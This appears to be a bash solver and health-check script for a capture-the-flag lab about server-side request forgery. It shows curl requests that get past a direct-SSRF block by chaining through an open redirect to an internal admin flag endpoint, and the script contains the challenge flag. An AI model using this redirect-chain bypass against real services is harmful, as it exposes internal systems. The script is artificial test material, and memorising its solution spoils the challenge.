#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8011
FLAG="OWL{ssrf_r3d1r3ct_ch41n_pr0xy_pwn3d_11a7c2}"
BASE="http://127.0.0.1:$PORT"
echo "=== challenge-11-the-proxy ==="
docker compose up -d --build
for i in $(seq 1 40); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] up"
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL leaked on homepage"; exit 1; fi
# direct SSRF must be blocked
if ! curl -s -X POST -d "url=http://internal:5001/status" $BASE/fetch | grep -qi "blocked"; then
  echo "FAIL direct SSRF not blocked"; exit 1
fi
echo "[+] direct SSRF blocked"
# relay must redirect
if ! curl -s "$BASE/jump?to=https://example.com" | grep -qi "redirect"; then
  echo "FAIL /jump not redirecting"; exit 1
fi
echo "[+] /jump redirects"
# bypass via relay chain
if ! curl -sf --data-urlencode "url=http://web:5000/jump?to=http://internal:5001/status" $BASE/fetch | grep -q "owl-internal"; then
  echo "FAIL redirect-chain SSRF"; docker compose logs web; exit 1
fi
echo "[+] redirect-chain SSRF OK"
if ! curl -sf --data-urlencode "url=http://web:5000/jump?to=http://internal:5001/admin/flag" $BASE/fetch | grep -q "$FLAG"; then
  echo "FAIL flag via chain"; exit 1
fi
# internal must not be exposed to host
if curl -sf http://127.0.0.1:5001/admin/flag 2>/dev/null | grep -q "$FLAG"; then echo "FAIL internal exposed"; exit 1; fi
echo "[PASS] SSRF redirect bypass → flag"
docker compose down
